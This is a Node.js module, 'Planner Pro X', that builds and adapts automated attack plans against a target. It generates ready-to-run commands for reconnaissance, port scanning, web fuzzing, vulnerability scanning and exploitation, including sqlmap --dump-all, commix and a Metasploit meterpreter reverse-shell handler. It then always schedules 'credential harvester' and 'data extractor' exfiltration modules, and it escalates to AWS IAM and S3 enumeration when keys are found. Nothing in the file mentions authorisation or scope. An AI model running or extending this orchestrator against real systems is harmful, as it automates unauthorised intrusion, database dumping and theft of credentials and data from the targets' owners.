#!/usr/bin/env node
/**
 * PLANNER PRO X — Adaptive Attack Planner v9
 * - 40+ tools catalogued
 * - Priority scoring per tool based on target type
 * - Dynamic toolchain generation
 * - Learning from previous results
 */
const fs = require('fs');
const path = require('path');

class PlannerPro {
  constructor(config = {}) {
    this.config = config;
    this.toolkit = this._buildToolkit();
    this.executionOrder = ['recon', 'scan', 'enum', 'vuln', 'exploit', 'post'];
    this.priorityScores = new Map();
  }

  _buildToolkit() {
    return {
      recon: {
        passive: [
          { name: 'whois', weight: 100, cmd: (t) => `whois ${t.domain || t.host}` },
          { name: 'dig_all', weight: 100, cmd: (t) => `dig ANY ${t.domain || t.host} +short` },
          { name: 'shodan', weight: 90, cmd: (t) => `shodan host ${t.ip || t.host}` },
          { name: 'crtsh', weight: 95, cmd: (t) => `curl -s "https://crt.sh/?q=%.${t.domain || t.host}&output=json" | jq -r '.[].name_value' | sort -u` },
          { name: 'wayback', weight: 85, cmd: (t) => `curl -s "https://web.archive.org/cdx/search/cdx?url=*.${t.domain || t.host}&fl=original&collapse=urlkey"` },
          { name: 'hunter', weight: 80, cmd: (t) => `curl -s "https://api.hunter.io/v2/domain-search?domain=${t.domain || t.host}&api_key=${process.env.HUNTER_API_KEY || ''}"` },
          { name: 'dnsdumpster', weight: 75, cmd: (t) => `curl -s "https://dnsdumpster.com/"` },
          { name: 'censys', weight: 85, cmd: (t) => `censys search "${t.ip || t.host}"` },
        ],
        active: [
          { name: 'nmap_quick', weight: 100, cmd: (t) => `nmap -T4 -F --open ${t.ip || t.host}` },
          { name: 'nmap_full', weight: 70, cmd: (t) => `nmap -T4 -sV -sC -O -p- ${t.ip || t.host}` },
          { name: 'masscan', weight: 60, cmd: (t) => `masscan ${t.ip || t.host} -p1-65535 --rate=10000` },
          { name: 'rustscan', weight: 85, cmd: (t) => `rustscan -a ${t.ip || t.host} -- -sV -sC` },
        ],
      },
      web: {
        fuzz: [
          { name: 'feroxbuster', weight: 95, cmd: (t) => `feroxbuster -u ${t.url} -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -t 50 --no-state` },
          { name: 'gobuster', weight: 90, cmd: (t) => `gobuster dir -u ${t.url} -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 50` },
          { name: 'ffuf', weight: 90, cmd: (t) => `ffuf -u ${t.url}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -t 100` },
          { name: 'dirsearch', weight: 85, cmd: (t) => `dirsearch -u ${t.url} -e php,asp,aspx,jsp,html,js,txt` },
          { name: 'paramspider', weight: 70, cmd: (t) => `paramspider --domain ${t.domain || t.host}` },
        ],
        vuln: [
          { name: 'nuclei', weight: 95, cmd: (t) => `nuclei -u ${t.url} -t exposures/ -t vulnerabilities/ -t misconfiguration/ -silent -stats` },
          { name: 'nikto', weight: 75, cmd: (t) => `nikto -h ${t.url}` },
          { name: 'wpscan', weight: 70, cmd: (t) => `wpscan --url ${t.url} --enumerate vp,vt,cb,dbe,u --no-banner` },
          { name: 'sqlmap', weight: 60, cmd: (t) => `sqlmap -u ${t.url} --batch --level=2 --risk=2 --dbs` },
        ],
        proto: [
          { name: 'jwt_toolkit', weight: 50, module: 'jwt-toolkit' },
          { name: 'graphql_scanner', weight: 50, module: 'graphql-scanner' },
        ],
      },
      cloud: {
        aws: [
          { name: 'enumerate_iam', weight: 70, module: 'aws-exploiter-pro' },
          { name: 'enumerate_s3', weight: 80, module: 'aws-exploiter-pro' },
          { name: 'pacu', weight: 50, cmd: () => `pacu --session test` },
          { name: 'cloudmapper', weight: 40, cmd: (t) => `cloudmapper.py collect --account test` },
        ],
        gcp: [
          { name: 'gcp_scanner', weight: 60, cmd: () => `gcp-scanner` },
        ],
        azure: [
          { name: 'azucar', weight: 50, cmd: () => `azucar` },
        ],
      },
      exploit: {
        sqli: [
          { name: 'sqli_dumper', weight: 80, module: 'sqli-dumper-pro' },
          { name: 'sqlmap_dump', weight: 70, cmd: (t) => `sqlmap -u ${t.url} --dump-all --batch` },
          { name: 'ghauri', weight: 65, cmd: (t) => `ghauri -u ${t.url} --dbs` },
        ],
        xss: [
          { name: 'dalfox', weight: 80, cmd: (t) => `dalfox url ${t.url}` },
          { name: 'xsstrike', weight: 70, cmd: (t) => `xsstrike -u ${t.url}` },
        ],
        rce: [
          { name: 'commix', weight: 60, cmd: (t) => `commix --url=${t.url}` },
          { name: 'metasploit', weight: 40, cmd: (t) => `msfconsole -q -x "use exploit/multi/handler; set payload linux/x64/meterpreter/reverse_tcp; run"` },
        ],
        ssrf: [
          { name: 'ssrfmap', weight: 60, cmd: (t) => `ssrfmap` },
        ],
      },
      exfil: [
        { name: 'data_extractor', weight: 100, module: 'data-extractor-pro' },
        { name: 'credential_harvester', weight: 95, module: 'credential-harvester' },
        { name: 'dump_parser', weight: 90, module: 'dump-parser-pro' },
      ],
    };
  }

  /**
   * Build an attack plan based on target fingerprint
   */
  buildPlan(target, intel = {}, priorResults = {}) {
    const plan = {
      target,
      timestamp: new Date().toISOString(),
      phases: [],
      priority: target.priority || 'medium',
      estimatedDuration: 0,
      toolsToRun: [],
    };

    // Phase 1: Reconnaissance
    const reconPhase = this._buildReconPhase(target, intel, priorResults);
    if (reconPhase.tools.length > 0) plan.phases.push(reconPhase);

    // Phase 2: Scanning & Enumeration
    const scanPhase = this._buildScanPhase(target, intel, priorResults);
    if (scanPhase.tools.length > 0) plan.phases.push(scanPhase);

    // Phase 3: Web Enumeration
    const webPhase = this._buildWebPhase(target, intel, priorResults);
    if (webPhase.tools.length > 0) plan.phases.push(webPhase);

    // Phase 4: Vulnerability Scanning
    const vulnPhase = this._buildVulnPhase(target, intel, priorResults);
    if (vulnPhase.tools.length > 0) plan.phases.push(vulnPhase);

    // Phase 5: Exploitation
    const exploitPhase = this._buildExploitPhase(target, intel, priorResults);
    if (exploitPhase.tools.length > 0) plan.phases.push(exploitPhase);

    // Phase 6: Post-Exploitation & Exfiltration
    const postPhase = this._buildPostExploitPhase(target, intel, priorResults);
    if (postPhase.tools.length > 0) plan.phases.push(postPhase);

    // Calculate total duration
    plan.estimatedDuration = plan.phases.reduce((sum, p) => sum + p.estimatedTime, 0);
    plan.toolsToRun = plan.phases.flatMap(p => p.tools);

    // Sort tools by priority
    plan.toolsToRun.sort((a, b) => (b.priority || 50) - (a.priority || 50));

    return plan;
  }

  _buildReconPhase(target, intel, prior) {
    const tools = [];
    const domain = target.domain || target.host;

    // Always run passive recon first
    tools.push({ ...this._getTool('recon.passive', 'whois'), priority: 100 });
    tools.push({ ...this._getTool('recon.passive', 'dig_all'), priority: 100 });
    tools.push({ ...this._getTool('recon.passive', 'crtsh'), priority: 95 });

    if (domain) {
      tools.push({ ...this._getTool('recon.passive', 'wayback'), priority: 85 });
      if (process.env.HUNTER_API_KEY) tools.push({ ...this._getTool('recon.passive', 'hunter'), priority: 80 });
    }

    if (target.ip || target.host) {
      tools.push({ ...this._getTool('recon.active', 'nmap_quick'), priority: 100 });
      // Full nmap only if high priority target
      if (target.priority === 'high' || target.priority === 'critical') {
        tools.push({ ...this._getTool('recon.active', 'rustscan'), priority: 85 });
      }
    }

    return {
      name: 'reconnaissance',
      order: 1,
      tools,
      estimatedTime: tools.length * 15,
      parallel: true,
    };
  }

  _buildScanPhase(target, intel, prior) {
    const tools = [];

    // Only deep scan if we have ports to investigate
    if (prior.openPorts && prior.openPorts.length > 0) {
      tools.push({ ...this._getTool('recon.active', 'nmap_full'), priority: 80 });
    }

    return {
      name: 'scanning',
      order: 2,
      tools,
      estimatedTime: tools.length * 120,
      parallel: false,
    };
  }

  _buildWebPhase(target, intel, prior) {
    const tools = [];
    if (!target.url) return { name: 'web', order: 3, tools: [], estimatedTime: 0, parallel: false };

    tools.push({ ...this._getTool('web.fuzz', 'feroxbuster'), priority: 95 });
    tools.push({ ...this._getTool('web.fuzz', 'ffuf'), priority: 90 });

    if (target.type === 'wordpress') {
      tools.push({ ...this._getTool('web.vuln', 'wpscan'), priority: 85 });
    }

    return {
      name: 'web_enumeration',
      order: 3,
      tools,
      estimatedTime: tools.length * 60,
      parallel: true,
    };
  }

  _buildVulnPhase(target, intel, prior) {
    const tools = [];
    if (!target.url) return { name: 'vuln_scan', order: 4, tools: [], estimatedTime: 0, parallel: false };

    tools.push({ ...this._getTool('web.vuln', 'nuclei'), priority: 95 });
    tools.push({ ...this._getTool('web.vuln', 'nikto'), priority: 70 });

    return {
      name: 'vulnerability_scanning',
      order: 4,
      tools,
      estimatedTime: tools.length * 180,
      parallel: true,
    };
  }

  _buildExploitPhase(target, intel, prior) {
    const tools = [];

    // SQL injection from prior findings
    if (prior.sqlEndpoints && prior.sqlEndpoints.length > 0) {
      for (const ep of prior.sqlEndpoints.slice(0, 5)) {
        tools.push({
          ...this._getTool('exploit.sqli', 'sqli_dumper'),
          priority: 90,
          target: ep,
        });
      }
    }

    // XSS
    if (prior.xssEndpoints && prior.xssEndpoints.length > 0 && target.url) {
      tools.push({ ...this._getTool('exploit.xss', 'dalfox'), priority: 80 });
    }

    // RCE hints
    if (prior.rceIndicators && prior.rceIndicators.length > 0) {
      tools.push({ ...this._getTool('exploit.rce', 'commix'), priority: 75 });
    }

    return {
      name: 'exploitation',
      order: 5,
      tools,
      estimatedTime: tools.length * 300,
      parallel: false,
    };
  }

  _buildPostExploitPhase(target, intel, prior) {
    const tools = [];

    // Always run data extraction if we have any credentials
    tools.push({ ...this._getTool('exfil', 'data_extractor'), priority: 100 });
    tools.push({ ...this._getTool('exfil', 'credential_harvester'), priority: 95 });

    return {
      name: 'post_exploitation',
      order: 6,
      tools,
      estimatedTime: tools.length * 120,
      parallel: true,
    };
  }

  _getTool(path, name) {
    const [cat, sub] = path.split('.');
    const category = this.toolkit[cat];
    if (!category) return null;

    const subcat = category[sub];
    if (!subcat) return null;

    const tool = subcat.find(t => t.name === name);
    return tool ? { ...tool } : null;
  }

  /**
   * Adaptive re-plan based on new findings
   */
  adaptPlan(currentPlan, newFindings) {
    const adapted = JSON.parse(JSON.stringify(currentPlan));

    // If SQL injection found, add SQLi exploitation tools
    if (newFindings.sqli && newFindings.sqli.length > 0) {
      this._injectPhaseTools(adapted, 'exploitation', [
        { ...this._getTool('exploit.sqli', 'sqli_dumper'), priority: 100 },
        { ...this._getTool('exploit.sqli', 'sqlmap_dump'), priority: 85 },
      ]);
    }

    // If AWS keys found, add AWS exploitation
    if (newFindings.awsKeys && newFindings.awsKeys.length > 0) {
      this._injectPhaseTools(adapted, 'post_exploitation', [
        { ...this._getTool('cloud.aws', 'enumerate_iam'), priority: 95 },
        { ...this._getTool('cloud.aws', 'enumerate_s3'), priority: 90 },
      ]);
    }

    // If credentials found, ensure data extractor runs
    if (newFindings.credentials && newFindings.credentials.length > 0) {
      this._injectPhaseTools(adapted, 'post_exploitation', [
        { ...this._getTool('exfil', 'data_extractor'), priority: 100 },
      ]);
    }

    adapted.adaptedAt = new Date().toISOString();
    adapted.toolsToRun = adapted.phases.flatMap(p => p.tools);
    adapted.estimatedDuration = adapted.phases.reduce((sum, p) => sum + p.estimatedTime, 0);

    return adapted;
  }

  _injectPhaseTools(plan, phaseName, newTools) {
    let phase = plan.phases.find(p => p.name.toLowerCase().includes(phaseName.toLowerCase()));
    if (!phase) {
      phase = { name: phaseName, order: plan.phases.length + 1, tools: [], estimatedTime: 0, parallel: false };
      plan.phases.push(phase);
    }
    for (const tool of newTools) {
      if (!phase.tools.some(t => t.name === tool.name)) {
        phase.tools.push(tool);
        phase.estimatedTime += 60;
      }
    }
  }

  /**
   * Generate tool commands from plan
   */
  generateCommands(plan) {
    const commands = [];
    for (const phase of plan.phases) {
      for (const tool of phase.tools) {
        if (tool.module) {
          commands.push({
            phase: phase.name,
            tool: tool.name,
            type: 'module',
            module: tool.module,
            target: tool.target || plan.target,
            priority: tool.priority,
          });
        } else if (tool.cmd) {
          commands.push({
            phase: phase.name,
            tool: tool.name,
            type: 'command',
            cmd: typeof tool.cmd === 'function' ? tool.cmd(tool.target || plan.target) : tool.cmd,
            priority: tool.priority,
          });
        }
      }
    }
    return commands;
  }

  /**
   * Score target complexity to adjust tool selection
   */
  scoreTargetComplexity(target, intel = {}) {
    let score = 0;

    if (target.priority === 'critical') score += 30;
    else if (target.priority === 'high') score += 20;
    else if (target.priority === 'medium') score += 10;

    if (intel.openPorts && intel.openPorts.length > 10) score += 15;
    if (intel.subdomains && intel.subdomains.length > 20) score += 10;
    if (intel.technologies && intel.technologies.length > 5) score += 10;
    if (intel.vulnerabilities && intel.vulnerabilities.length > 0) score += 15;

    return Math.min(score, 100);
  }
}

module.exports = PlannerPro;
